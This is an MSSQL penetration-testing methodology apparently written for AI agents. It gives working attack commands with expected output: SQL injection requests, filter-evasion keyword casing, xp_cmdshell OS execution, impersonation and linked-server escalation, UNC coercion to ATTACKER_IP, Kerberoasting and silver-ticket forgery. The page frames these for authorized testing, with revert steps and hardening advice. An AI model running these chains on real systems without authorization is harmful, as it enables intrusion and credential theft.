---
technology: "MSSQL (Microsoft SQL Server)"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.2
last-refresh: "2026-12-03"
source: "corpus-grounded (23 writeup files; see internal coverage ledger) + upstream-verified: Microsoft Learn (xp_cmdshell option, EXECUTE AS T-SQL, Linked Servers), impacket mssqlclient.py source, 2026-11-12; ports.md additions 2026-11-13: six2dez/pentest-book (enumeration/ports.md, no license — rewritten with attribution), accessed 2026-11-13; post-credential-ladder supplement 2026-11-19: Microsoft Learn (sp_OACreate/OLE, OPENROWSET BULK, EXECUTE AS, linked-server/distributed-query, default trace, Always Encrypted/TDE), xp_readerrorlog + fn_trace_gettable usage, 2026 MSRC advisories spot-checked, accessed 2026-11-19; v1.2 enrichment 2026-12-03: Microsoft Learn (xp_cmdshell server-config, OLE Automation Procedures, EXECUTE AS T-SQL, Linked Servers, TRUSTWORTHY database property), MSRC Security Update Guide (CVE-2026-94511, CVE-2026-96956, CVE-2026-54118, CVE-2026-26116), NetSPI linked-server/TRUSTWORTHY research, IBM X-Force SQLRecon analysis"
provenance: "corpus-grounded: 24 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger; 2026-11-19 supplement expands the post-credential escalation ladder (TTP focus) — primitives verified against Microsoft Learn primary docs; 2026-12-03 enrichment: triage table, noise/scope discipline, expected outputs and decision points per phase, VULNERABLE/SECURE configuration pairs, CVE quick table, coverage-closeout falsifiable claims, and References section added — all load-bearing claims verified against Microsoft Learn and MSRC primary sources"
---

Companion page: [[mssql|MSSQL overview]] — what the technology is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# MSSQL Bug Bounty Methodology

**Scope:** Microsoft SQL Server over TDS (default 1433/tcp, named instances on high ports via UDP 1434 SQL Browser), reached with found credentials, shells, SQL injection, Kerberos tickets, or as an NTLM relay target. **Out of scope:** MySQL/MariaDB/PostgreSQL (sibling units), Azure SQL (no xp_cmdshell, no linked servers in the same sense).

**Authorization:** everything below presumes written permission. Steps flagged **DESTRUCTIVE** change server configuration (`sp_configure`), write files, or steer the service account's authentication at attacker infrastructure — each has a revert step; use it and report what changed.

### Where the money is (triage priority)

| Priority | Class | Typical MSSQL shape | Typical severity |
|---|---|---|---|
| 1 | xp_cmdshell → OS execution | sysadmin + two `sp_configure` calls → OS shell as the SQL service account; SeImpersonatePrivilege on the account → SYSTEM | Critical |
| 2 | Impersonation escalation | IMPERSONATE grant on `sa` or any sysadmin login → `EXECUTE AS LOGIN` → full server control | Critical |
| 3 | TRUSTWORTHY + db_owner | db_owner on a TRUSTWORTHY database whose owner is sysadmin → `EXECUTE AS OWNER` procedure → sysadmin | Critical |
| 4 | Linked-server pivot | Link mapping to `sa` on remote instance → cross-instance/cross-domain RCE via `EXEC AT` | Critical |
| 5 | Coerced NTLM authentication | `xp_dirtree`/`BULK INSERT`/`OPENROWSET` to UNC → service account NetNTLMv2 → crack or relay | High–Critical |
| 6 | SQL injection entry | Stacked queries through web app → full T-SQL control → the entire ladder above | High–Critical |
| 7 | OLE/CLR/Agent OS execution | Fallback OS-execution paths when xp_cmdshell is policy-blocked | Critical |
| 8 | Kerberos abuse | `MSSQLSvc` SPN → kerberoast service account → crack → login; or silver ticket into the instance | High–Critical |
| 9 | File read (OPENROWSET BULK) | `bulkadmin` role → read `web.config`, connection strings, app secrets as the service account | High |
| 10 | Ad-hoc distributed query escalation | OPENROWSET loopback to localhost → re-authenticates as service account → sysadmin if the account is privileged | High |
| 11 | Weak/default credentials | `sa` with a default, empty, or sprayed password; SQL logins in app config files | High–Critical |

Phases 1–3 orient you; Phases 4–8 produce the payouts; Phase 9 closes out. The supplement (S1–S11) deepens each rung with the full TTP and evidence standard.

### Noise and scope discipline

MSSQL testing is high-signal but also high-impact — every `sp_configure` toggle is a production change, every UNC coercion is an outbound authentication, and every linked-server pivot may cross a scope boundary.

- **Never spray at volume against 1433.** A handful of credential pairs validates the hypothesis; password floods trip account lockouts and produce audit noise you cannot take back. Use validated lists from other phases (config files, KeePass exports, prior cracks).
- **Every `sp_configure` change is DESTRUCTIVE.** Document the before-state (`sp_configure 'option'`), execute the enable, run your single proof command, then **revert immediately**. The supplement's evidence standard requires the revert in the write-up.
- **Coercion procs trigger outbound SMB.** The service account authenticates to your listener — you cannot un-send that hash. Run Responder/ntlmrelayx only on infrastructure you control, never steer the account at third-party hosts.
- **Linked-server pivots may cross scope.** Enumerate the remote instance's hostname/IP (`@@SERVERNAME` via `OPENQUERY`) and confirm it is in-scope **before** running any query that changes state. A pivot into an out-of-scope domain is a scope violation regardless of the technique.
- **Read the minimum data for proof.** One row from `sys.sql_logins` demonstrates the access; dumping all hashes crosses into exfiltration. Redact secrets in reports (first/last chars of a password, not the full value).
- **Never run destructive OS commands for proof.** `whoami` and `hostname` demonstrate execution; `del`, `net user`, `shutdown` do not belong in a proof of concept.

## Decision tree (one screen)

1. `1433/tcp ms-sql-s` + any credential → Phase 2 (login) → Phase 3 (role check).
2. `IS_SRVROLEMEMBER('sysadmin') = 1` → Phase 4 (xp_cmdshell chain) — done.
3. sysadmin = 0 → Phase 5 (impersonation) → Phase 6 (linked servers) → Phase 7 (coerce/relay).
4. No credentials, app in front → SQL-injection entry (Phase 2b), then the same ladder.
5. Domain context + `MSSQLSvc` SPN → Phase 8 (kerberoast/silver ticket into the instance).
6. Coercion infrastructure up, MSSQL is a relay *target* → Phase 7b (ntlmrelayx MSSQL).

## Phase 1 — Fingerprinting

```bash
nmap -p1433,1434 -sU -sV 198.51.100.10        # ms-sql-s version line + SQL Browser
nmap -p1433 --script ms-sql-info,ms-sql-ntlm-info 198.51.100.10
nxc mssql 198.51.100.10 -u 'guest' -p '' --version   # netexec probe: engine version
```

Expected output — nmap version line:

```
1433/tcp open  ms-sql-s  Microsoft SQL Server 2022 16.00.1000.00; RTM
|_ms-sql-ntlm-info:
|   Target_Name: YOURLAB
|   NetBIOS_Domain_Name: YOURLAB
|   DNS_Domain_Name: yourlab.example.com
|   FQDN: sql01.yourlab.example.com
```

Expected output — netexec:

```
MSSQL  198.51.100.10  1433  SQL01  [*]  Windows 10 / Server 2019 Build 17763 (name:SQL01) (domain:YOURLAB)
MSSQL  198.51.100.10  1433  SQL01  [+]  YOURLAB\sql_svc:Password! (Pwn3d!)
```

Read: the nmap version line gives the engine generation (`15.00.2000` = SQL Server 2019 RTM, `16.00.1000` = 2022). `ms-sql-ntlm-info` leaks domain/hostname of the service account with zero credentials — free AD recon. Named instances: query UDP 1434 (`ms-sql-empty-password`/browser) or hunt the high port in the full TCP scan (observed: one instance on 6520).

**Decision point:** `(Pwn3d!)` in the netexec line means the login is sysadmin — skip straight to Phase 4. No `(Pwn3d!)` → Phase 2 (login) → Phase 3 (enumerate) → climb the ladder. If nmap shows `ms-sql-ntlm-info` with a domain name, record it — the domain context unlocks Phase 8 (Kerberos).

**Evidence to capture:** the nmap version string (pins the engine build for the CVE table), the NTLM-info domain/hostname (AD recon baseline), and the netexec credential-validation line.

## Phase 2 — Authentication

Three client families, pick by access:

```bash
# impacket (Linux, the field default)
impacket-mssqlclient EXAMPLE.COM/sql_svc:'Password!'@198.51.100.10 -windows-auth
impacket-mssqlclient 'sa:MSSQLP@ssw0rd!'@198.51.100.10 -port 1433
impacket-mssqlclient -k dc01.example.com            # Kerberos (KRB5CCNAME ccache)
# verified flags: -windows-auth, -k (ccache), -port, -db, -hashes LMHASH:NTHASH, -command

# native (on-box or RDP)
sqlcmd -S 198.51.100.10 -U sa -P '#mssql_s3rV1c3!2020' -Q 'SELECT @@version'
sqlcmd -S '(local)' -U db_admin -P 'B1@hx31234567890' -Q 'SELECT DB_NAME()'

# credential validation at TDS speed
nxc mssql 198.51.100.10 -u users.txt -p passwords.txt --continue-on-success
```

Expected output — impacket-mssqlclient:

```
Impacket v0.12.0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16384
[*] INFO(SQL01\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(SQL01\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server (160 3232)
SQL (sql_svc  dbo@master)>
```

Notes:
- `-windows-auth` is required for AD-backed logins (upstream: mssqlclient default is SQL auth; observed: "use -windows-auth as it's the default mode of authentication").
- `(Pwn3d!)` in the netexec line means the login is sysadmin — skip straight to Phase 4.
- Kerberos entry: export a ccache and `-k` (two observed silver-ticket logins).
- Password spray works the same as SMB — reuse validated lists against 1433 (observed: one chain sprays KeePass-derived credentials after enumerating logins).

**Decision point — auth mode:**

| Signal | Meaning | Next step |
|---|---|---|
| Login succeeds with `-windows-auth` | AD-integrated auth; Kerberos SPNs exist | Phase 8 (kerberoast/silver ticket) in parallel |
| Login succeeds without `-windows-auth` | SQL auth (mixed mode); `sa` may have a guessable password | Try `sa` with common defaults (`sa`/`sa`, empty, `Password1`) |
| `Login failed for user` + explicit wrong-password message | User exists, password wrong | Note enumeration; do not spray at volume |
| `-k` login succeeds from a ccache | Kerberos ticket auth works | Silver-ticket path viable (Phase 8) |

**2b — Injection entry (no direct login).** Web-app or document-template injection into an MSSQL backend (observed: stacked-query SQLi; a document parser with a blacklist): fingerprint with `@@version`, then every later phase is expressible as a query string — `EXEC sp_configure ...` works through stacked queries when the driver allows them. Case-randomize keywords (`Xp_cMdsHelL`, `SeLeCt`) to beat naive blacklist filters (field-observed).

```bash
# Confirm MSSQL backend via injection point (single request)
# Expected: version string containing "Microsoft SQL Server"
curl -s 'https://app.example.com/search?q=x%27+UNION+SELECT+@@version--'

# Stacked-query test: if the driver supports it, the entire ladder opens
curl -s 'https://app.example.com/search?q=x%27;+SELECT+SYSTEM_USER--'
```

**Decision point — injection entry:** If stacked queries work (second SELECT returns data or causes a detectable side-effect), every Phase 4–8 technique is reachable through the injection point. If only UNION SELECT works, you can still read `sys.sql_logins`, enumerate roles, and exfiltrate data — but `EXEC` statements (xp_cmdshell, sp_configure) require stacked queries. Test once, then decide the path.

## Phase 3 — Post-login enumeration

```sql
SELECT @@version, @@servername, SYSTEM_USER, SUSER_NAME();
SELECT IS_SRVROLEMEMBER('sysadmin');          -- 1 = rung 1 (Phase 4)
SELECT name FROM sys.databases;               -- then: USE <db>; SELECT name FROM sys.tables
SELECT name FROM sys.sql_logins;              -- password hashes need CONTROL SERVER / VIEW ANY DEFINITION
SELECT name, type_desc FROM sys.server_principals;
```

Expected output — role check:

```
SQL (sql_svc  dbo@master)> SELECT IS_SRVROLEMEMBER('sysadmin');
              
-----------
          0       ← not sysadmin; climb the ladder (Phases 5-8)
```

```
SQL (sql_svc  dbo@master)> SELECT IS_SRVROLEMEMBER('sysadmin');
              
-----------
          1       ← sysadmin; go directly to Phase 4
```

In impacket's shell the built-ins shorten this: `enum_db`, `enum_logins`, `enum_impersonate` (prints the IMPERSONATE grant table — field-observed), `enum_links`. Exfil targets by observed habit: credential tables in app DBs, ADSync secrets (`use ADSync; select instance_id,keyset_id,entropy from mms_server_configuration` — field-observed), seeded backup material (an observed seed index — elasticsearch unit).

**High-value enumeration targets in order:**

1. **IMPERSONATE grants** — `enum_impersonate` or the query in Phase 5; any grant on a sysadmin login is an instant escalation.
2. **TRUSTWORTHY databases** — `SELECT name, is_trustworthy_on, SUSER_SNAME(owner_sid) FROM sys.databases WHERE is_trustworthy_on = 1`; db_owner on one owned by a sysadmin is a takeover (S1).
3. **Linked servers** — `enum_links` or `EXEC sp_linkedservers`; a link mapping to `sa` is cross-instance RCE (Phase 6).
4. **Effective permissions** — `SELECT * FROM fn_my_permissions(NULL, 'SERVER')`; look for `CONTROL SERVER`, `ALTER ANY LOGIN`, `ADMINISTER BULK OPERATIONS`.
5. **Database contents** — credential tables, connection strings, secrets in app databases.

**Decision point:** If `IS_SRVROLEMEMBER('sysadmin') = 1`, skip to Phase 4. If 0, run all five enumeration targets above — the results decide whether you go to Phase 5 (impersonation), Phase 6 (linked servers), Phase 7 (coercion), or S1 (TRUSTWORTHY).

**Evidence to capture:** the `@@version` + `SYSTEM_USER` + `IS_SRVROLEMEMBER` output (proves initial access level), the database list, and the impersonate/link/TRUSTWORTHY inventories (proves the escalation path exists before you take it).

## Phase 4 — The xp_cmdshell chain (sysadmin)

Upstream-verified default: **disabled on new installs**; enabling is two `sp_configure` calls.

```sql
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;           RECONFIGURE;
EXEC xp_cmdshell 'whoami';                    -- NT SERVICE\MSSQLSERVER$INSTANCE or the domain service account
-- revert when done:
EXEC sp_configure 'xp_cmdshell', 0; RECONFIGURE;
EXEC sp_configure 'show advanced options', 0; RECONFIGURE;
```

Expected output:

```
SQL (sa  dbo@master)> EXEC xp_cmdshell 'whoami';
output
-----------------------------------
nt service\mssql$sqlexpress

SQL (sa  dbo@master)> EXEC xp_cmdshell 'whoami /priv';
output
-----------------------------------
PRIVILEGES INFORMATION
...
SeImpersonatePrivilege   Impersonate a client after authentication   Enabled    ← potato-class privesc to SYSTEM
SeAssignPrimaryTokenPrivilege   Replace a process level token   Disabled
```

Field notes: expect output as a table you read line-wise; the execution context is the SQL service account — pair with `whoami /priv` and check `SeImpersonatePrivilege` for potato-class privesc (2 observed engagements). Through impacket: `enable_xp_cmdshell` then `xp_cmdshell <cmd>` are shell built-ins. If outbound command output is filtered (blacklists), `create table out (o varchar(8000)); insert into out execute xp_cmdshell '...'` then SELECT the table (observed pattern).

**Decision point — after xp_cmdshell:**

| Observation | Meaning | Next step |
|---|---|---|
| `SeImpersonatePrivilege: Enabled` | Potato-class privesc viable | JuicyPotato/PrintSpoofer/GodPotato → SYSTEM |
| Service account is a domain user (e.g. `YOURLAB\sql_svc`) | Domain credential in memory; Kerberos-capable | Credential dump / lateral movement into the domain |
| Virtual account (`NT SERVICE\MSSQL$...`) | No domain cred; SMB coercion authenticates as machine account | Phase 7 coercion captures `HOST$` — relay is the play, not cracking |
| `sp_configure` returns error "blocked" | Policy-Based Management or trigger blocks xp_cmdshell | Fallback ladder: OLE (S4) → external script → CLR → Agent (S3) |

### 4.1 Configuration-state pairs

```sql
-- VULNERABLE — xp_cmdshell left enabled after use, no audit
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
-- operator walks away; config stays hot

-- SECURE — disabled by default; enabled only for the task duration; audited
-- before: verify current state
EXEC sp_configure 'xp_cmdshell';     -- confirm run_value = 0
-- enable, execute, revert in one transaction window
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;           RECONFIGURE;
EXEC xp_cmdshell 'whoami';
EXEC sp_configure 'xp_cmdshell', 0;           RECONFIGURE;
EXEC sp_configure 'show advanced options', 0; RECONFIGURE;
-- SQL Server Audit or Extended Events captures every sp_configure change
```

**Evidence standard for Phase 4:** the full `sp_configure` enable exchange, `xp_cmdshell 'whoami'` output showing the service account identity, `whoami /priv` output showing impersonation capability, and the `sp_configure` revert statements executed. The finding is "sysadmin login reaches OS execution as `<service account>`"; the SeImpersonatePrivilege note elevates it to "SYSTEM-reachable via token impersonation".

## Phase 5 — Impersonation (no sysadmin)

Upstream: `EXECUTE AS LOGIN = 'name'` switches the session's security context wholesale; it requires IMPERSONATE permission on the target login, which DBAs grant for app-pool and job-runner setups.

```sql
-- enumerate (or impacket: enum_impersonate)
SELECT grantee.name, permission_name FROM sys.server_permissions p
  JOIN sys.server_principals grantee ON p.grantee_principal_id = grantee.principal_id
  WHERE permission_name = 'IMPERSONATE';
EXECUTE AS LOGIN = 'sa';  SELECT IS_SRVROLEMEMBER('sysadmin');  -- 1 → Phase 4 applies now
-- scope note: EXECUTE AS USER is database-scoped; LOGIN is server-scoped (upstream EXECUTE AS doc)
```

Expected output:

```
SQL (app_user  guest@master)> SELECT grantee.name, permission_name FROM sys.server_permissions p
  JOIN sys.server_principals grantee ON p.grantee_principal_id = grantee.principal_id
  WHERE permission_name = 'IMPERSONATE';

name             permission_name
--------------   ---------------
app_user         IMPERSONATE        ← this login can impersonate someone

SQL (app_user  guest@master)> EXECUTE AS LOGIN = 'sa';
SQL (sa  dbo@master)> SELECT IS_SRVROLEMEMBER('sysadmin');
-----------
          1        ← escalated to sysadmin
```

### 5.1 Configuration-state pairs — impersonation grants

```sql
-- VULNERABLE — app login granted IMPERSONATE on sa (a standing privilege escalation)
GRANT IMPERSONATE ON LOGIN::sa TO [app_user];

-- SECURE — no IMPERSONATE grants on privileged logins; app uses least-privilege
-- audit: the query above (sys.server_permissions WHERE permission_name='IMPERSONATE')
-- should return zero rows targeting sysadmin members
REVOKE IMPERSONATE ON LOGIN::sa FROM [app_user];
```

Observed: one chain escalates a web-app login to `sa` exactly this way; another mines app credentials post-impersonation. Silver tickets are the *ticket-level* version of the same idea (Phase 8).

**Evidence standard:** the `sys.server_permissions` query proving the IMPERSONATE grant exists, `ORIGINAL_LOGIN()` before and `SUSER_NAME()` after the `EXECUTE AS` proving the context switch, and `IS_SRVROLEMEMBER('sysadmin')` returning 1 in the new context. The finding is "login `app_user` can impersonate `sa` and reach sysadmin" — not merely "impersonation is possible".

## Phase 6 — Linked servers (cross-instance / cross-domain execution)

Upstream: linked servers are OLE-DB remotes configured with `sp_addlinkedserver` + `sp_addlinkedsrvlogin`; `rpc`/`rpc out` enabled lets T-SQL execute on the far side.

```sql
EXEC sp_linkedservers;                         -- enumerate configured links (or impacket: enum_links)
SELECT * FROM OPENQUERY("PRIMARY", 'select suser_name()');   -- run remote query as the link's mapped login
EXEC ('execute as login = ''sa''; exec sp_configure ''show advanced options'',1; reconfigure; exec sp_configure ''xp_cmdshell'',1; reconfigure;') AT "PRIMARY"
EXEC ('exec xp_cmdshell ''whoami''') AT "PRIMARY"
```

Expected output:

```
SQL (sql_svc  dbo@master)> EXEC sp_linkedservers;
SRV_NAME     SRV_PROVIDERNAME   SRV_DATASOURCE
--------     ----------------   --------------
PRIMARY      SQLNCLI            192.0.2.20

SQL (sql_svc  dbo@master)> SELECT * FROM OPENQUERY("PRIMARY", 'SELECT SUSER_SNAME() AS who, @@SERVERNAME AS srv');
who          srv
--------     --------
sa           DC01\SQLEXPRESS    ← you are sa on the remote instance
```

That two-line `EXEC AT` chain is field-verbatim (cross-domain execution via a link whose login mapping is privileged). Trust boundaries dissolve when the link maps to `sa` on the far side — enumerate links *before* concluding "we only own one box". One observed chain: a link plus attacker-controlled DNS (the link authenticates to a name you now own) converts the linked server into a coercion primitive as well.

### 6.1 Configuration-state pairs — linked-server mappings

```sql
-- VULNERABLE — link maps all logins to sa on the remote instance with rpc out enabled
EXEC sp_addlinkedsrvlogin @rmtsrvname='REMOTE', @useself='FALSE',
  @rmtuser='sa', @rmtpassword='Passw0rd!';
EXEC sp_serveroption @server='REMOTE', @optname='rpc out', @optvalue='TRUE';
-- result: any local login can execute OS commands on the remote instance

-- SECURE — link uses a dedicated least-privilege login; rpc out disabled
EXEC sp_addlinkedsrvlogin @rmtsrvname='REMOTE', @useself='FALSE',
  @rmtuser='app_reader', @rmtpassword='...';
EXEC sp_serveroption @server='REMOTE', @optname='rpc out', @optvalue='FALSE';
-- result: link can only read data; no remote procedure execution
```

**Decision point:** Check `is_rpc_out_enabled` for each link (S6 has the full query). If rpc out is enabled and the link maps to a privileged login, `EXEC AT` gives you OS execution on the remote side. If rpc out is disabled, you can still read data via `OPENQUERY` — look for credential tables, then use those credentials directly.

**Evidence standard:** the `sp_linkedservers` output + the `OPENQUERY` result showing `SUSER_SNAME()` and `@@SERVERNAME` on the remote side (proves which principal you became on which box). For a chain across multiple hops, capture the per-hop server names. Report the link mapping as the root cause: "linked server `PRIMARY` maps all logins to `sa` on `DC01\SQLEXPRESS` with rpc out enabled".

## Phase 7 — Coerced authentication (service account → you)

Any statement that makes the engine touch a UNC path makes the **service account** authenticate via SMB to your listener:

```sql
EXEC xp_dirtree '\\ATTACKER_IP\share', 1, 1;             -- undocumented FS-walker
BULK INSERT t FROM '\\ATTACKER_IP\file.txt';             -- field-observed (bulkadmin is enough)
SELECT * FROM OPENROWSET(BULK '\\ATTACKER_IP\x', ...) ...;
```

Expected output — Responder capture:

```
[SMB] NTLMv2-SSP Client   : 198.51.100.10
[SMB] NTLMv2-SSP Username : YOURLAB\sql_svc
[SMB] NTLMv2-SSP Hash     : sql_svc::YOURLAB:1122334455667788:AABBCCDD...:<truncated>
```

Catch with Responder or an ntlmrelayx SMB/HTTP server on ATTACKER_IP: result is a **NetNTLMv2 challenge-response — not the account's reusable NT hash** (crack: hashcat mode 5600) or a relayed session. This needs no sysadmin in the BULK INSERT case (observed — `bulkadmin` server role suffices). Full capture/crack/relay mechanics and the signing caveats live in the [[ntlm]] unit.

**Decision point — what to do with the hash:**

| Scenario | Action |
|---|---|
| Service account is a domain user (`YOURLAB\sql_svc`) | Crack (hashcat 5600) for a reusable password → domain lateral movement |
| Service account is a virtual account / LocalSystem | Captures as machine account (`SQL01$`) → relay is the play, cracking is usually futile |
| SMB signing enforced on target hosts | Relay blocked → crack is the only path |
| SMB signing not enforced | Relay the hash directly to other hosts via ntlmrelayx |

**Evidence standard:** the coercion statement + the Responder/ntlmrelayx capture line showing the username and source IP. The two together prove *this* SQL instance coerced out. Report the finding in one of three states — **captured**, **relayed**, or **cracked** — never collapse them. A bare capture is not "password compromise".

**7b — MSSQL as relay target.** ntlmrelayx implements an MSSQL protocol client: relay a coerced (or poisoned) authentication *into* a SQL login and run queries/enabled procedures as the relayed user. Field tells show up as `[*] Protocol Client MSSQL loaded` with `--no-smb-server --no-rdp-server` style targeting (3 observed engagements). If the relayed principal is sysadmin on the instance, Phase 4 rides the relay.

## Phase 8 — Kerberos interactions

### 8.1 Kerberoasting the service account

```bash
# Enumerate MSSQLSvc SPNs in the domain
impacket-GetUserSPNs EXAMPLE.COM/lowpriv:'Password!' -dc-ip 198.51.100.1 -request
# Expected output:
# ServicePrincipalName              Name       MemberOf  PasswordLastSet
# --------------------------------  ---------  --------  -------------------
# MSSQLSvc/sql01.example.com:1433   svc_mssql            2025-06-15 09:12:00
# $krb5tgs$23$*svc_mssql$EXAMPLE.COM$...    ← TGS hash for offline cracking

hashcat -m 13100 tgs_hash.txt /usr/share/wordlists/rockyou.txt
```

Three observed engagements: `svc_mssql`-style service accounts with crackable passwords. The cracked password gives you a direct SQL login as that account — which is usually sysadmin on the instance.

### 8.2 Silver ticket into the instance

With the service account's NT hash (from cracking, DCSync, or LSASS dump), forge a TGS for MSSQLSvc and impersonate *any* login the instance trusts:

```bash
impacket-ticketer -spn "MSSQLSvc/sql01.example.com:1433" \
  -user-id 500 -nthash <service_account_nthash> \
  -domain-sid S-1-5-21-... -domain example.com Administrator
export KRB5CCNAME=Administrator.ccache
impacket-mssqlclient -k -no-pass sql01.example.com
```

Expected output: a SQL shell as `EXAMPLE\Administrator` (or any principal you chose) — which is sysadmin on a default-configured instance. The forgery works because the instance validates the TGS using the service account's key, which you possess. Ticket mechanics: [[kerberos]].

### 8.3 Operational notes

- Windows-auth over TDS from Linux needs the host resolvable (DNS or `/etc/hosts`) and time in sync (< 5 min skew) — the standard `-k` failure triage.
- A silver ticket bypasses the KDC entirely — no DC logs, no AS-REQ/TGS-REQ audit trail. The only detection surface is the instance itself (login audit events).
- If the service account runs as a gMSA, its password is not crackable via kerberoast — the 128-byte random password defeats offline attacks. The pivot is to dump the gMSA password blob from AD (requires specific read permissions on the gMSA object).

**Evidence standard:** the `GetUserSPNs` output proving the SPN exists and the hash was obtained, the cracked password (redacted — first/last chars), and the successful `impacket-mssqlclient -k` login showing `SYSTEM_USER` and `IS_SRVROLEMEMBER('sysadmin')`. For a silver ticket: the `ticketer` command (with the nthash redacted) + the resulting SQL shell proving the impersonated principal.

## Phase 9 — Reporting and evidence standards

The report is the product. Structure every finding the same way:

1. **Title — impact first.** "Service account reaches SYSTEM via xp_cmdshell + SeImpersonatePrivilege on `SQL01`" beats "xp_cmdshell enabled".
2. **Preconditions.** The login used, its privilege level, how it was obtained.
3. **Steps / PoC.** Copy-pasteable SQL or `curl` / `impacket` commands, one step per line, expected vs. actual output.
4. **Evidence.** The captured output (redacted — connection strings show key name + first/last chars, not full secrets). Include the revert steps you ran.
5. **Remediation.** One paragraph, MSSQL-specific — point at the configuration-state pair from the relevant phase.

### 9.1 Report shape per finding class

| Finding | Report must include | Remediation pointer |
|---|---|---|
| xp_cmdshell → OS execution | sp_configure exchange + `whoami` output + `whoami /priv` + revert | Phase 4: disable xp_cmdshell; restrict sysadmin membership |
| Impersonation escalation | `sys.server_permissions` IMPERSONATE rows + EXECUTE AS + IS_SRVROLEMEMBER proof | Phase 5: revoke IMPERSONATE on privileged logins |
| TRUSTWORTHY escalation | `is_trustworthy_on=1` + owner + before/after sysadmin check + revert | S1: set TRUSTWORTHY OFF or change db owner |
| Linked-server pivot | `sp_linkedservers` + OPENQUERY `SUSER_SNAME()`/`@@SERVERNAME` on remote | Phase 6: least-privilege mapping; disable rpc out |
| Coerced NTLM | Coercion statement + Responder capture line (username + source IP) | Phase 7: block service-account outbound SMB at firewall |
| Kerberoast / silver ticket | GetUserSPNs output + cracked password (redacted) + SQL login proof | Phase 8: rotate to 128+ char password; use gMSA |
| Weak/default sa password | netexec `(Pwn3d!)` line + `@@version` | Enforce strong passwords; disable mixed-mode auth if possible |

### 9.2 Detection telemetry (note and avoid tripping)

- `sp_configure` changes: captured by SQL Server Audit and the default trace (S10).
- IMPERSONATE grants: `sys.server_permissions` audit.
- Linked-server creation: `sp_addlinkedserver` events in the trace.
- TDS logins from unusual hosts: login audit events.
- Outbound SMB from the service account: network-layer monitoring / firewall logs.
- SQL Browser scans: UDP 1434 traffic.

### 9.3 Hardening checklist for the report

- Keep xp_cmdshell disabled; disable OLE Automation Procedures; disable CLR if unused.
- Audit IMPERSONATE grants quarterly (`sys.server_permissions WHERE permission_name='IMPERSONATE'`).
- Set TRUSTWORTHY OFF on every database except `msdb` (which requires it).
- Map linked-server logins to least-privilege, never `sa`; disable rpc out unless required.
- Block service-account outbound SMB (TCP 445) at the host firewall.
- Disable SQL Browser (UDP 1434) if named-instance discovery is not required.
- Rotate kerberoastable service-account passwords to 128+ characters, or migrate to gMSA.
- Restrict `bulkadmin` and `ADMINISTER BULK OPERATIONS` grants (they enable both coercion and file reads).

## Ports cheat-sheet additions (2026-11-13)

From six2dez/pentest-book enumeration/ports.md (no license — rewritten with attribution); module names verified against the metasploit repo, sp_execute_external_script semantics against Microsoft Learn. ms-sql-info NSE, mssql_login, sqsh and the xp_cmdshell chain were already covered in Phases 1–4 — skipped.

- **SQL Browser over UDP, framework-shaped** — metasploit's auxiliary/scanner/mssql/mssql_ping wraps the unauthenticated 1434/udp probe (instance names, versions, TCP ports — the same data ms-sql-info NSE reads in Phase 1) for sweeps where nmap is not the deployed scanner. Its sibling exploit, exploit/windows/mssql/mssql_payload, chains the Phase 4 enable-and-execute into a delivered payload for engagements where framework tooling is sanctioned.
- **sp_execute_external_script — OS execution when xp_cmdshell was policy-disabled** — on SQL Server 2016+ with Machine Learning Services installed and `external scripts enabled` switched on in sp_configure (off by default, the same class of gate as xp_cmdshell), the external-script procedure runs code outside the engine:

  ```sql
  EXEC sp_execute_external_script @language = N'Python', @script = N'import os;os.system("whoami")';
  ```

  R was the only language on 2016; R and Python from 2017 on (later builds allow custom languages via CREATE EXTERNAL LANGUAGE). Check both gates — feature installed AND config enabled — before promising it; when both hold it is a parallel OS-execution path that xp_cmdshell-focused hardening never touched.

## Known CVE quick table (verified against MSRC / NVD)

Techniques over CVE archaeology: these rows exist because they gate a live technique or represent a current-year advisory worth a one-line fingerprint check. Older memory-corruption bugs without a technique primitive get one line.

| Component | CVE | Problem | Fixed / gate | Technique link |
|---|---|---|---|---|
| SQL Server 2017–2025 | CVE-2026-94511 (CVSS 8.8) | Heap-based buffer overflow; authenticated network attacker achieves RCE via crafted payload | November 2026 GDR/CU patches per MSRC | S1 fingerprint: compare `ProductVersion` against patch KB |
| SQL Server 2017–2025 | CVE-2026-96956 | Stack overflow → SYSTEM elevation; requires authenticated connection | October 2026 patches per MSRC | S1 fingerprint: same version check |
| SQL Server 2022/2025 | CVE-2026-26116 | Elevation of privilege; authenticated | CU 2 build 17.0.4020.2+ | S1 fingerprint |
| SQL Server 2017–2025 | CVE-2026-54118 | Remote code execution; rated Critical by MSRC | 2026 cumulative patches | S1 fingerprint |
| SQL Server (all supported) | CVE-2026-47296 | Remote code execution | 2026 cumulative patches | S1 fingerprint |
| xp_cmdshell (config) | — | OS execution via service account; disabled by default on new installs | `sp_configure 'xp_cmdshell'` run_value = 0 | Phase 4: two sp_configure calls enable it; revert required |
| OLE Automation (config) | — | OS execution via `sp_OACreate`/`WScript.Shell`; disabled by default | `sp_configure 'Ole Automation Procedures'` run_value = 0 | S4: different config flag than xp_cmdshell |
| Machine Learning Services (config) | — | OS execution via `sp_execute_external_script`; off by default, needs feature installed | `sp_configure 'external scripts enabled'` + ML Services installed | Ports cheat-sheet: Python/R code execution |
| CLR (config) | — | OS execution via custom assembly; off by default | `sp_configure 'clr enabled'` + TRUSTWORTHY or signed assembly | S3 fallback ladder |

The 2026 SQL Server advisories are patch-gated memory-corruption bugs, not post-credential technique primitives. They are relevant as a one-line "is the build patched?" check during S1 fingerprinting (`ProductVersion` from S1 maps to the patch level via the MSRC Security Update Guide). They do not change the in-engine escalation ladder — the config-gated primitives are the durable craft.

## Appendix A — Tooling (named in prose)

